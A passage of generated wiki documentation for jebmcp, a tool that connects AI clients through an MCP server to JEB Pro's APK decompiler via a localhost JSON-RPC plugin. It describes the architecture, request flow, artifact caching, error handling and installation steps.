        exec(compile(code, GENERATED_PY, "exec"))

generate()
```

This allows the tool definitions to be regenerated without modifying `server.py`. Each tool follows this pattern:

```python
@mcp.tool()
def get_manifest(filepath: str) -> str:
    """Get the manifest of the given APK file"""
    return make_jsonrpc_request("get_manifest", filepath)
```

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:71-82]()

---

### 3. Synchronous Blocking Operations

All operations are **synchronous and blocking** because:
- APK decompilation is CPU-intensive and cannot be meaningfully parallelized per request
- JEB's API is not thread-safe for concurrent analysis of the same artifact
- The HTTP server uses `serve_forever()` with blocking request handlers in [MCP.py:307]()

This is appropriate for reverse engineering workflows where analysis quality matters more than throughput.

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:296-320]()

---

### 4. Error Propagation

Errors propagate through three layers:

```mermaid
graph TB
    Layer1["JEB API Exception"] --> Layer2["@jsonrpc method<br/>caught by RPCRegistry"]
    Layer2 --> Layer3["JSONRPCError<br/>(code -32603)"]
    Layer3 --> Layer4["HTTP Response<br/>{error: {...}}"]
    Layer4 --> Layer5["make_jsonrpc_request()<br/>raises Exception"]
    Layer5 --> Layer6["FastMCP propagates to client"]
```

The `RPCRegistry.dispatch()` method in [MCP.py:99-151]() catches all exceptions and wraps them in JSON-RPC error format. The `make_jsonrpc_request()` function in [server.py:37-44]() re-raises them as Python exceptions for the FastMCP layer to handle.

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:99-151](), [jeb-mcp/src/jeb_mcp/server.py:37-44]()

---

### 5. Manual Plugin Activation

The JEB plugin must be **manually started** by the user via JEB's script selector (`File → Scripts → MCP`). It is not automatically loaded on JEB startup. This design:
- Avoids port conflicts when multiple JEB instances are running
- Allows users to control when the MCP endpoint is available
- Simplifies debugging by making the server lifecycle explicit

The plugin lifecycle is managed by the `MCP` class implementing `IScript.run()` and `IScript.term()` in [MCP.py:817-830]().

**Sources:** [README.md:16-23](), [jeb-mcp/src/jeb_mcp/MCP.py:817-830]()

---

## Architecture Summary

| Aspect | Design Choice | Rationale |
|--------|---------------|-----------|
| **Process Model** | Dual-process (FastMCP + JEB) | Incompatible Python versions (3.11+ vs Jython 2.7) |
| **Communication** | HTTP JSON-RPC on localhost:16161 | Language-agnostic, debuggable, firewall-friendly |
| **State Management** | Stateless frontend, stateful backend | FastMCP can restart; JEB maintains artifact cache |
| **Concurrency** | Synchronous blocking | Appropriate for CPU-intensive decompilation |
| **Error Handling** | JSON-RPC error codes + stack traces | Standardized error format with debugging info |
| **Tool Definition** | Code generation (server_generated.py) | Schema-driven API, separates definition from translation logic |
| **Resource Limits** | 10-APK FIFO cache | Prevents memory exhaustion during batch analysis |
| **Activation** | Manual script execution | User control over server lifecycle |

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:1-92](), [jeb-mcp/src/jeb_mcp/MCP.py:1-830](), [README.md:1-132]()

---

# Page: JEB Pro Plugin (MCP.py)

# JEB Pro Plugin (MCP.py)

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)

</details>



## Purpose and Scope

This document provides comprehensive documentation of the **MCP.py plugin** that runs inside JEB Pro's Jython environment. The plugin implements a JSON-RPC 2.0 server that exposes JEB Pro's decompilation and analysis capabilities to external clients via HTTP.

For information about installing and configuring the plugin, see [Installation and Setup](#2.1). For details about the FastMCP server that connects to this plugin, see [FastMCP Server](#3). For the complete API reference of available methods, see [API Reference](#4).

---

## Overview

The MCP.py plugin is a **Python 2.7/Jython-compatible script** that extends JEB Pro with a network-accessible JSON-RPC interface. It serves as the **analysis backend** in the jebmcp architecture, bridging external AI tools with JEB Pro's powerful APK decompilation engine.

**Key Characteristics:**

| Property | Value |
|----------|-------|
| Language | Python 2.7 (Jython compatible) |
| Interface | `IScript` from JEB SDK |
| Protocol | JSON-RPC 2.0 over HTTP |
| Endpoint | `http://127.0.0.1:16161/mcp` |
| Execution Model | Daemon thread within JEB process |
| State Management | 10-APK FIFO cache + per-APK metadata cache |

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:1-830](), [README.md:16-22]()

---

## Plugin Architecture

The following diagram shows the internal structure of the MCP.py plugin and how its components interact:

### Component Architecture Diagram

```mermaid
graph TB
    subgraph "MCP Class (IScript Implementation)"
        MCP_INIT["MCP.__init__()"]
        MCP_RUN["MCP.run(ctx)"]
        MCP_TERM["MCP.term()"]
        MCP_SERVER_REF["self.server: Server"]
    end
    
    subgraph "Server Class"
        SERVER_INIT["Server.__init__()"]
        SERVER_START["Server.start()"]
        SERVER_STOP["Server.stop()"]
        SERVER_RUN["Server._run_server()"]
        SERVER_THREAD["self.server_thread: Thread"]
        SERVER_INSTANCE["self.server: MCPHTTPServer"]
    end
    
    subgraph "HTTP Layer"
        MCPHTTPSERVER["MCPHTTPServer<br/>(BaseHTTPServer.HTTPServer)"]
        JSONRPCREQUESTHANDLER["JSONRPCRequestHandler<br/>(BaseHTTPRequestHandler)"]
        DO_POST["do_POST()"]
    end
    
    subgraph "RPC Dispatch Layer"
        RPC_REGISTRY["RPCRegistry<br/>rpc_registry"]
        REGISTER["register(func)"]
        DISPATCH["dispatch(method, params)"]
        JSONRPC_DECORATOR["@jsonrpc decorator"]
    end
    
    subgraph "Business Logic (16 Methods)"
        PING["ping()"]
        GET_MANIFEST["get_manifest()"]
        GET_CLASS["get_class_decompiled_code()"]
        GET_METHOD["get_method_decompiled_code()"]
        GET_CALLERS["get_method_callers()"]
        RENAME_CLASS["rename_class_name()"]
        OTHER_METHODS["+ 10 other methods"]
    end
    
    subgraph "Artifact Management"
        GET_OR_LOAD["getOrLoadApk(filepath)"]
        ARTIFACT_QUEUE["artifactQueue: list<br/>(max 10 items)"]
        APK_CACHE["apk_cached_data: dict<br/>(per-APK cache)"]
    end
    
    subgraph "JEB Pro APIs"
        CTX_GLOBAL["CTX (global IScript context)"]
        ENGINES_CTX["engctx.getEnginesContext()"]
        PROJECT["project.getLiveArtifacts()"]
        ARTIFACT["Artifact & FileInput"]
        DEX_UNIT["IDexUnit & IApkUnit"]
        DECOMPILER["DecompilerHelper"]
    end
    
    MCP_INIT --> MCP_SERVER_REF
    MCP_RUN --> SERVER_START
    MCP_TERM --> SERVER_STOP
    MCP_SERVER_REF --> SERVER_INIT
    
    SERVER_START --> SERVER_THREAD
    SERVER_THREAD --> SERVER_RUN
    SERVER_RUN --> MCPHTTPSERVER
    SERVER_STOP --> SERVER_INSTANCE
    
    MCPHTTPSERVER --> JSONRPCREQUESTHANDLER
    JSONRPCREQUESTHANDLER --> DO_POST
    DO_POST --> RPC_REGISTRY
    
    RPC_REGISTRY --> DISPATCH
    JSONRPC_DECORATOR --> REGISTER
    REGISTER --> RPC_REGISTRY
    
    DISPATCH --> PING
    DISPATCH --> GET_MANIFEST
    DISPATCH --> GET_CLASS
    DISPATCH --> GET_METHOD
    DISPATCH --> GET_CALLERS
    DISPATCH --> RENAME_CLASS
    DISPATCH --> OTHER_METHODS
    
    GET_MANIFEST --> GET_OR_LOAD
    GET_CLASS --> GET_OR_LOAD
    GET_METHOD --> GET_OR_LOAD
    GET_CALLERS --> GET_OR_LOAD
    RENAME_CLASS --> GET_OR_LOAD
    
    GET_OR_LOAD --> ARTIFACT_QUEUE
    GET_OR_LOAD --> APK_CACHE
    GET_OR_LOAD --> CTX_GLOBAL
    
    CTX_GLOBAL --> ENGINES_CTX
    ENGINES_CTX --> PROJECT
    PROJECT --> ARTIFACT
    ARTIFACT --> DEX_UNIT
    DEX_UNIT --> DECOMPILER
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:817-830](), [jeb-mcp/src/jeb_mcp/MCP.py:263-320](), [jeb-mcp/src/jeb_mcp/MCP.py:91-161](), [jeb-mcp/src/jeb_mcp/MCP.py:361-403]()

---

## Request Processing Flow

The following sequence diagram shows how a JSON-RPC request is processed from arrival to response:

### JSON-RPC Request Processing

```mermaid
sequenceDiagram
    participant Client as External Client<br/>(FastMCP server)
    participant Handler as JSONRPCRequestHandler
    participant Registry as RPCRegistry
    participant Method as @jsonrpc Method<br/>(e.g., get_class_decompiled_code)
    participant ArtMgmt as getOrLoadApk()
    participant JEB as JEB Core APIs<br/>(DecompilerHelper)
    
    Client->>Handler: POST /mcp<br/>{"jsonrpc":"2.0","method":"get_class_decompiled_code","params":[...]}
    activate Handler
    
    Handler->>Handler: Parse JSON request body
    Handler->>Handler: Validate JSON-RPC 2.0 format
    
    Handler->>Registry: dispatch(method, params)
    activate Registry
    
    Registry->>Registry: Lookup method in self.methods{}
    Registry->>Registry: get_type_hints(func)
    Registry->>Registry: Validate & convert params
    
    Registry->>Method: Call with converted params
    activate Method
    
    Method->>ArtMgmt: getOrLoadApk(filepath)
    activate ArtMgmt
    
    ArtMgmt->>ArtMgmt: Check artifactQueue for existing
    
    alt Artifact not loaded
        ArtMgmt->>ArtMgmt: Check queue size vs MAX_OPENED_ARTIFACTS (10)
        
        alt Queue full
            ArtMgmt->>ArtMgmt: Pop oldest from artifactQueue
            ArtMgmt->>JEB: RuntimeProjectUtil.destroyLiveArtifact()
        end
        
        ArtMgmt->>JEB: project.processArtifact()
        JEB-->>ArtMgmt: ILiveArtifact
        ArtMgmt->>ArtMgmt: Add to artifactQueue
        ArtMgmt->>ArtMgmt: Clear apk_cached_data
    end
    
    ArtMgmt-->>Method: IApkUnit
    deactivate ArtMgmt
    
    Method->>JEB: apk.getDex()
    Method->>JEB: codeUnit.getClass(signature)
    Method->>JEB: DecompilerHelper.getDecompiler()
    Method->>JEB: decomp.decompileClass()
    Method->>JEB: decomp.getDecompiledClassText()
    
    JEB-->>Method: Decompiled source code string
    Method-->>Registry: Return result
    deactivate Method
    
    Registry-->>Handler: Return result
    deactivate Registry
    
    Handler->>Handler: Build JSON response<br/>{"jsonrpc":"2.0","result":"...", "id":...}
    Handler->>Handler: Set Content-Type: application/json
    
    Handler->>Client: HTTP 200 + JSON response body
    deactivate Handler
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:178-252](), [jeb-mcp/src/jeb_mcp/MCP.py:99-151](), [jeb-mcp/src/jeb_mcp/MCP.py:562-594](), [jeb-mcp/src/jeb_mcp/MCP.py:361-403]()

---

## Key Components

### MCP Class (IScript Implementation)

The `MCP` class at [jeb-mcp/src/jeb_mcp/MCP.py:817-830]() implements JEB Pro's `IScript` interface, making it executable as a plugin:

```python
class MCP(IScript):
    def __init__(self):
        self.server = Server()
        print("[MCP] Plugin loaded")

    def run(self, ctx):
        global CTX
        CTX = ctx
        self.server.start()
        print("[MCP] Plugin running")

    def term(self):
        self.server.stop()
```

**Lifecycle Methods:**

| Method | Purpose | When Called |
|--------|---------|-------------|
| `__init__()` | Initialize `Server` instance | Plugin load time |
| `run(ctx)` | Store global context, start HTTP server | User executes script in JEB |
| `term()` | Gracefully shutdown HTTP server | JEB application exit |

The global `CTX` variable at [jeb-mcp/src/jeb_mcp/MCP.py:814]() stores the `IScript` context, providing access to JEB's engine infrastructure for all RPC methods. For detailed lifecycle management, see [Plugin Lifecycle](#2.4).

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:817-830]()

---

### Server Class

The `Server` class at [jeb-mcp/src/jeb_mcp/MCP.py:263-320]() manages the HTTP server lifecycle on a daemon thread:

**Key Attributes:**

| Attribute | Type | Purpose |
|-----------|------|---------|
| `HOST` | `str` | Fixed to `"127.0.0.1"` (localhost only) |
| `PORT` | `int` | Fixed to `16161` |
| `server` | `MCPHTTPServer` | HTTP server instance |
| `server_thread` | `threading.Thread` | Daemon thread running server |
| `running` | `bool` | Server state flag |

**Methods:**

- `start()` [jeb-mcp/src/jeb_mcp/MCP.py:272-281](): Creates daemon thread, calls `_run_server()`
- `stop()` [jeb-mcp/src/jeb_mcp/MCP.py:283-294](): Calls `server.shutdown()`, joins thread
- `_run_server()` [jeb-mcp/src/jeb_mcp/MCP.py:296-319](): Binds to port, handles errors, calls `serve_forever()`

The daemon thread ensures JEB can exit cleanly without explicitly stopping the server. For details on the JSON-RPC protocol implementation, see [JSON-RPC Server](#2.2).

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:263-320]()

---

### RPCRegistry and Dispatch System

The `RPCRegistry` class at [jeb-mcp/src/jeb_mcp/MCP.py:91-151]() provides method registration and dispatch:

```python
class RPCRegistry(object):
    def __init__(self):
        self.methods = {}

    def register(self, func):
        self.methods[func.__name__] = func
        return func

    def dispatch(self, method, params):
        # Method lookup, validation, and invocation
```

The `@jsonrpc` decorator at [jeb-mcp/src/jeb_mcp/MCP.py:157-160]() registers methods with the global `rpc_registry` instance:

```python
@jsonrpc
def get_class_decompiled_code(filepath, class_signature):
    # Implementation...
```

**Dispatch Process:**

1. Look up method name in `self.methods` dictionary
2. Extract type hints using `get_type_hints(func)` [jeb-mcp/src/jeb_mcp/MCP.py:38-56]()
3. Convert and validate parameters against type hints
4. Invoke method with converted parameters
5. Return result or raise `JSONRPCError`

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:91-151](), [jeb-mcp/src/jeb_mcp/MCP.py:157-160]()

---

### Artifact Management System

The plugin manages APK artifacts using a **FIFO queue** with a maximum capacity of 10 items:

### Artifact Management Architecture

```mermaid
graph LR
    subgraph "Global State"
        ARTIFACT_QUEUE["artifactQueue: list<br/>[ILiveArtifact, ...]"]
        APK_CACHE["apk_cached_data: dict<br/>{'manifest': str, 'exported_activities': list}"]
        MAX_CONST["MAX_OPENED_ARTIFACTS = 10"]
    end
    
    subgraph "Queue Operations"
        ADD["addArtifactToQueue(artifact)<br/>artifactQueue.append()"]
        GET["getArtifactFromQueue()<br/>artifactQueue.pop(0)"]
        CLEAR["clearArtifactQueue()<br/>artifactQueue = list()"]
    end
    
    subgraph "Core Function: getOrLoadApk()"
        CHECK_EXIST["Check if artifact already<br/>in project.getLiveArtifacts()"]
        CHECK_SIZE["len(artifactQueue) >= 10?"]
        DESTROY_OLD["Get oldest via getArtifactFromQueue()<br/>RuntimeProjectUtil.destroyLiveArtifact()"]
        LOAD_NEW["project.processArtifact()<br/>Artifact(filepath, FileInput(File()))"]
        ADD_TO_QUEUE["addArtifactToQueue()"]
        CLEAR_CACHE["apk_cached_data.clear()"]
    end
    
    CHECK_EXIST -->|Not found| CHECK_SIZE
    CHECK_SIZE -->|Yes| DESTROY_OLD
    CHECK_SIZE -->|No| LOAD_NEW
    DESTROY_OLD --> LOAD_NEW
    LOAD_NEW --> ADD_TO_QUEUE
    LOAD_NEW --> CLEAR_CACHE
    
    ADD_TO_QUEUE --> ADD
    ADD --> ARTIFACT_QUEUE
    GET --> ARTIFACT_QUEUE
    CLEAR --> ARTIFACT_QUEUE
    
    CLEAR_CACHE --> APK_CACHE
```

**Key Functions:**

| Function | Location | Purpose |
|----------|----------|---------|
| `getOrLoadApk(filepath)` | [jeb-mcp/src/jeb_mcp/MCP.py:361-403]() | Load or retrieve cached APK artifact |
| `addArtifactToQueue(artifact)` | [jeb-mcp/src/jeb_mcp/MCP.py:337-339]() | Append artifact to queue |
| `getArtifactFromQueue()` | [jeb-mcp/src/jeb_mcp/MCP.py:342-346]() | Pop oldest artifact (FIFO) |
| `clearArtifactQueue()` | [jeb-mcp/src/jeb_mcp/MCP.py:349-352]() | Reset queue to empty list |

**Cache Behavior:**

The `apk_cached_data` dictionary at [jeb-mcp/src/jeb_mcp/MCP.py:358]() stores per-APK metadata to avoid redundant parsing:

- **Keys:** `"manifest"`, `"exported_activities"`
- **Lifetime:** Cleared when a new APK is loaded at [jeb-mcp/src/jeb_mcp/MCP.py:397]()
- **Usage:** `get_manifest()` at [jeb-mcp/src/jeb_mcp/MCP.py:422-423](), `get_all_exported_activities()` at [jeb-mcp/src/jeb_mcp/MCP.py:465-466]()

For detailed artifact management strategies and memory considerations, see [APK Artifact Management](#2.3).

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:333-403](), [jeb-mcp/src/jeb_mcp/MCP.py:355-358]()

---

## API Surface Overview

The plugin exposes **16 methods** via the `@jsonrpc` decorator, organized into functional categories:

| Category | Methods | Purpose |
|----------|---------|---------|
| **Connectivity** | `ping()` | Health check |
| **Manifest Analysis** | `get_manifest()`, `get_all_exported_activities()`, `get_exported_activities_count()`, `get_an_exported_activity_by_index()` | APK metadata and component discovery |
| **Decompilation** | `get_class_decompiled_code()`, `get_method_decompiled_code()` | Source code retrieval |
| **Code Navigation** | `get_method_callers()`, `get_method_overrides()` | Cross-reference analysis |
| **Class Introspection** | `get_superclass()`, `get_interfaces()`, `get_class_methods()`, `get_class_fields()` | Type hierarchy and structure |
| **Refactoring** | `rename_class_name()`, `rename_method_name()`, `rename_class_field()` | Code transformation |

**Method Signature Pattern:**

All non-ping methods follow this pattern:

```python
@jsonrpc
def method_name(filepath, additional_params...):
    """Docstring describing purpose and signature format"""
    apk = getOrLoadApk(filepath)
    # Use JEB APIs to perform operation
    return result
```

The `filepath` parameter must be an **absolute path** to an APK file. Methods use **Java-style internal addresses** for classes, methods, and fields (e.g., `Lcom/example/MainActivity;`).

For complete method signatures, parameters, return types, and examples, see [API Reference](#4). For signature format details, see [Signature Format Reference](#4.7).

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:327-811]()

---

## Python 2.7 Compatibility Considerations

The plugin implements several **compatibility shims** to work with Jython's Python 2.7 environment:

### Import Compatibility

| Python 3 | Python 2.7 Equivalent | Location |
|----------|----------------------|----------|
| `http.server` | `BaseHTTPServer` | [jeb-mcp/src/jeb_mcp/MCP.py:80]() |
| `urllib.parse` | `urlparse` | [jeb-mcp/src/jeb_mcp/MCP.py:23]() |
| `typing` module | Mock classes (`Any`, `Callable`, `TypedDict`) | [jeb-mcp/src/jeb_mcp/MCP.py:29-77]() |

### Type Hints Mock

The `get_type_hints()` function at [jeb-mcp/src/jeb_mcp/MCP.py:38-56]() provides a Python 2.7-compatible implementation:

```python
def get_type_hints(func):
    """Mock for get_type_hints that works with Python 2.7 functions"""
    hints = {}
    import inspect
    args, varargs, keywords, defaults = inspect.getargspec(func)
    for arg in args:
        if arg not in hints:
            hints[arg] = Any
    return hints
```

This allows the `RPCRegistry` to introspect method signatures without Python 3's `typing.get_type_hints()`.

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:22-77]()

---

## Error Handling

The plugin uses a custom `JSONRPCError` exception at [jeb-mcp/src/jeb_mcp/MCP.py:83-88]() for standardized error responses:

### JSON-RPC Error Codes

| Code | Message | When Raised | Source |
|------|---------|-------------|--------|
| `-32700` | Parse error | Invalid JSON in request body | [jeb-mcp/src/jeb_mcp/MCP.py:199]() |
| `-32600` | Invalid Request | Missing `jsonrpc`, `method`, or invalid structure | [jeb-mcp/src/jeb_mcp/MCP.py:210-214]() |
| `-32601` | Method not found | RPC method name not in registry | [jeb-mcp/src/jeb_mcp/MCP.py:101]() |
| `-32602` | Invalid params | Parameter count/names don't match signature | [jeb-mcp/src/jeb_mcp/MCP.py:112-137]() |
| `-32603` | Internal error | Unhandled exception during method execution | [jeb-mcp/src/jeb_mcp/MCP.py:228-232]() |
| `-32098` | Invalid endpoint | Request path is not `/mcp` | [jeb-mcp/src/jeb_mcp/MCP.py:183]() |

**Error Response Format:**

```json
{
  "jsonrpc": "2.0",
  "error": {
    "code": -32603,
    "message": "Internal error (please report a bug)",
    "data": "Traceback: ..."
  },
  "id": 1
}
```

For troubleshooting common errors, see [API Call Failures](#8.3).

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:83-88](), [jeb-mcp/src/jeb_mcp/MCP.py:163-256]()

---

## Integration with FastMCP Server

The MCP.py plugin operates as a **server** in the jebmcp architecture, but from the perspective of external clients, it acts as a **backend service**:

### Communication Flow Between Components

```mermaid
graph TB
    subgraph "External Client (e.g., RooCode)"
        CLIENT["AI Tool"]
    end
    
    subgraph "FastMCP Server Process (server.py)"
        FASTMCP["FastMCP Instance"]
        TOOLS["@mcp.tool Functions"]
        JSONRPC_CLIENT["make_jsonrpc_request()"]
    end
    
    subgraph "JEB Pro Application"
        JEB_GUI["JEB Pro GUI"]
        MCP_PY["MCP.py Plugin<br/>(this document)"]
        JSONRPC_SERVER["JSONRPCRequestHandler<br/>localhost:16161/mcp"]
        RPC_REGISTRY["RPCRegistry"]
        METHODS["16 @jsonrpc Methods"]
        JEB_APIS["JEB Core APIs<br/>(DecompilerHelper, IDexUnit, etc.)"]
    end
    
    CLIENT -->|"MCP Protocol<br/>(stdio)"| FASTMCP
    FASTMCP --> TOOLS
    TOOLS --> JSONRPC_CLIENT
    
    JSONRPC_CLIENT -->|"HTTP POST<br/>JSON-RPC 2.0"| JSONRPC_SERVER
    
    JEB_GUI -->|"User runs script"| MCP_PY
    MCP_PY --> JSONRPC_SERVER
    JSONRPC_SERVER --> RPC_REGISTRY
    RPC_REGISTRY --> METHODS
    METHODS --> JEB_APIS
    
    JSONRPC_SERVER -->|"JSON Response"| JSONRPC_CLIENT
    JSONRPC_CLIENT -->|"MCP Tool Result"| FASTMCP
    FASTMCP -->|"MCP Protocol<br/>(stdio)"| CLIENT
```

**Protocol Translation:**

1. **Client → FastMCP:** MCP protocol over stdio (see [FastMCP Server](#3))
2. **FastMCP → MCP.py:** JSON-RPC 2.0 over HTTP POST to `http://127.0.0.1:16161/mcp`
3. **MCP.py → JEB:** Direct Java API calls via Jython

The FastMCP server is **stateless** and can be restarted independently, while the MCP.py plugin is **stateful** (maintains artifact queue) and must remain running throughout a session.

For FastMCP server implementation details, see [Server Architecture](#3.1). For JSON-RPC client implementation, see [JSON-RPC Client](#3.2).

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:163-252](), [README.md:1-22]()

---

## Installation Requirements

The MCP.py plugin requires:

| Requirement | Specification | Notes |
|-------------|---------------|-------|
| **JEB Pro** | Commercial license | Must have active installation |
| **Python Environment** | Jython (built into JEB) | Plugin runs in JEB's Jython 2.7 interpreter |
| **File Location** | `$JEB_INSTALL_DIR/scripts/` | Plugin must be in JEB's scripts directory |
| **Network** | Localhost only | Server binds to `127.0.0.1:16161` |
| **Permissions** | Port 16161 available | No firewall blocking localhost |

**No external Python packages are required** for the plugin itself, as it only uses standard library modules and JEB's built-in Java/Jython bridge.

For step-by-step installation instructions, see [Installation and Setup](#2.1).

**Sources:** [README.md:10-22](), [jeb-mcp/src/jeb_mcp/MCP.py:1-26]()

---

## Thread Safety and Concurrency

The plugin uses **limited thread safety** mechanisms:

**Thread Model:**

- **Main Thread:** JEB Pro GUI thread executes `MCP.run()` at [jeb-mcp/src/jeb_mcp/MCP.py:822-826]()
- **Daemon Thread:** HTTP server runs on separate daemon thread at [jeb-mcp/src/jeb_mcp/MCP.py:278-281]()
- **Request Handling:** Each HTTP request is handled on the server thread (sequential processing)

**Global State:**

| Variable | Thread Access | Protection |
|----------|---------------|------------|
| `CTX` | Set once during `run()`, read-only thereafter | No lock needed |
| `artifactQueue` | Modified during `getOrLoadApk()` calls | **Not thread-safe** |
| `apk_cached_data` | Modified during `getOrLoadApk()` calls | **Not thread-safe** |
| `rpc_registry` | Set at module load, read-only thereafter | No lock needed |

**Concurrency Limitations:**

The plugin does **not implement locks** around `artifactQueue` or `apk_cached_data` modifications. This is acceptable because:

1. `BaseHTTPServer.HTTPServer` processes requests **sequentially** on the server thread
2. Only one RPC method executes at a time
3. JEB Pro's internal state is not designed for concurrent access from multiple threads

For production use with multiple concurrent clients, additional synchronization would be required.

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:263-320](), [jeb-mcp/src/jeb_mcp/MCP.py:333-358]()

---

## Logging and Debugging

The plugin uses **print statements** for logging, which appear in JEB Pro's logger window:

### Log Message Categories

| Prefix | Purpose | Example |
|--------|---------|---------|
| `[MCP]` | Plugin lifecycle events | `[MCP] Server started at http://127.0.0.1:16161` |
| (none) | JEB API operations | `rename class: Foo to Bar` |
| (none) | Error details | `Method not found: Lcom/example/Test;` |

**Key Log Points:**

- Plugin initialization: [jeb-mcp/src/jeb_mcp/MCP.py:820]()
- Server startup: [jeb-mcp/src/jeb_mcp/MCP.py:303-305](), [jeb-mcp/src/jeb_mcp/MCP.py:826]()
- Server shutdown: [jeb-mcp/src/jeb_mcp/MCP.py:294]()
- Artifact unloading: [jeb-mcp/src/jeb_mcp/MCP.py:386-388]()
- Method renaming: [jeb-mcp/src/jeb_mcp/MCP.py:757](), [jeb-mcp/src/jeb_mcp/MCP.py:781](), [jeb-mcp/src/jeb_mcp/MCP.py:808]()

**HTTP Request Logging:**

The `JSONRPCRequestHandler.log_message()` method at [jeb-mcp/src/jeb_mcp/MCP.py:254-256]() is **overridden to suppress logging**, preventing verbose HTTP access logs from cluttering the console.

**Exception Tracebacks:**

Unhandled exceptions are caught at [jeb-mcp/src/jeb_mcp/MCP.py:226-232]() and returned to clients with full tracebacks in the `error.data` field for debugging.

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:254-256](), [jeb-mcp/src/jeb_mcp/MCP.py:226-232](), [jeb-mcp/src/jeb_mcp/MCP.py:817-830]()

---

# Page: Installation and Setup

# Installation and Setup

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)

</details>



This page provides detailed instructions for installing and configuring the `MCP.py` plugin within JEB Pro. The plugin implements a JSON-RPC server that allows external MCP clients to interact with JEB Pro's decompilation and analysis capabilities.

**Scope**: This page covers only the JEB Pro plugin component. For information about setting up the FastMCP server component that communicates with the plugin, see [Running the Server](#3.3). For client configuration (RooCode, Cline, Cursor), see [Client Configuration](#5).

## Prerequisites

Before installing the MCP plugin, ensure you have:

| Requirement | Details | Notes |
|------------|---------|-------|
| **JEB Pro** | Licensed installation | The plugin runs inside JEB's Jython environment |
| **Scripts Directory** | `$JEB_INSTALLATION_DIR/scripts/` | Must be writable |
| **Jython Runtime** | Bundled with JEB Pro | Plugin uses Python 2.7-compatible Jython |

**Important**: The MCP plugin itself does not require Python 3.11+. The Python 3.11+ requirement applies only to the FastMCP server (see [Server Architecture](#3.1)). The plugin runs in JEB Pro's built-in Jython 2.7 environment.

**Sources**: [README.md:10-14](), [jeb-mcp/src/jeb_mcp/MCP.py:1-24]()

## Installation Process

### Step 1: Locate the JEB Scripts Directory

The JEB Pro scripts directory location varies by operating system and installation method. Common locations include:

```
Windows:   C:\Program Files\JEB\scripts\
Linux:     /opt/jeb/scripts/ or ~/jeb/scripts/
macOS:     /Applications/JEB.app/Contents/scripts/
```

Verify the directory exists and is writable. If the `scripts` directory does not exist, create it.

### Step 2: Copy the Plugin File

Copy `MCP.py` from this repository to the JEB scripts directory:

```bash
# From repository root
cp jeb-mcp/src/jeb_mcp/MCP.py $JEB_INSTALLATION_DIR/scripts/
```

**File Placement Diagram**

```mermaid
graph TB
    subgraph Repository["jebmcp Repository"]
        REPO_FILE["jeb-mcp/src/jeb_mcp/MCP.py"]
    end
    
    subgraph JEB["JEB Pro Installation"]
        SCRIPTS_DIR["$JEB_INSTALLATION_DIR/scripts/"]
        MCP_FILE["MCP.py"]
        OTHER_SCRIPTS["...other scripts..."]
        
        SCRIPTS_DIR --> MCP_FILE
        SCRIPTS_DIR --> OTHER_SCRIPTS
    end
    
    REPO_FILE -->|"copy"| MCP_FILE
    
    subgraph JEB_RUNTIME["JEB Pro Runtime"]
        JYTHON["Jython 2.7 Interpreter"]
        ISCRIPT["IScript Interface"]
        
        JYTHON -->|"loads"| MCP_FILE
        MCP_FILE -->|"implements"| ISCRIPT
    end
```

**Sources**: [README.md:16](), [README.md:110]()

### Step 3: Verify File Placement

Ensure `MCP.py` is visible to JEB Pro:

1. Launch JEB Pro application
2. Navigate to **File → Scripts → Scripts selector...**
3. Verify `MCP.py` appears in the scripts list

If the script does not appear, check:
- File permissions (must be readable by JEB process)
- File encoding (should be UTF-8)
- No syntax errors preventing script parsing

**Sources**: [README.md:17-18](), [README.md:110-111]()

## Starting the Plugin

### Manual Activation

The MCP plugin must be manually started each time you launch JEB Pro. It is not automatically loaded on startup.

**Activation Steps**:

1. Open JEB Pro application
2. Click **File** menu
3. Select **Scripts → Scripts selector...**
4. Locate and select `MCP.py` in the list
5. Click **Run** or double-click the script

**Plugin Startup Sequence**

```mermaid
sequenceDiagram
    participant User
    participant JEB_GUI as "JEB Pro GUI"
    participant MCP_class as "MCP(IScript)"
    participant Server_class as "Server"
    participant Thread as "daemon Thread"
    participant HTTPServer as "MCPHTTPServer"
    
    User->>JEB_GUI: File→Scripts→Run MCP.py
    activate JEB_GUI
    
    JEB_GUI->>MCP_class: __init__()
    activate MCP_class
    MCP_class->>Server_class: Server()
    activate Server_class
    Server_class-->>MCP_class: server instance
    deactivate Server_class
    MCP_class->>JEB_GUI: print("[MCP] Plugin loaded")
    deactivate MCP_class
    
    JEB_GUI->>MCP_class: run(ctx)
    activate MCP_class
    MCP_class->>MCP_class: CTX = ctx
    MCP_class->>Server_class: start()
    activate Server_class
    
    Server_class->>Thread: Thread(target=_run_server)
    activate Thread
    Server_class->>Thread: thread.daemon = True
    Server_class->>Thread: thread.start()
    Server_class-->>MCP_class: return
    deactivate Server_class
    
    MCP_class->>JEB_GUI: print("[MCP] Plugin running")
    deactivate MCP_class
    deactivate JEB_GUI
    
    Thread->>HTTPServer: MCPHTTPServer((127.0.0.1, 16161))
    activate HTTPServer
    Thread->>JEB_GUI: print("[MCP] Server started at...")
    Thread->>HTTPServer: serve_forever()
    
    Note over HTTPServer: Listening on<br/>localhost:16161/mcp
    
    HTTPServer-->>Thread: [running indefinitely]
    deactivate Thread
    deactivate HTTPServer
```

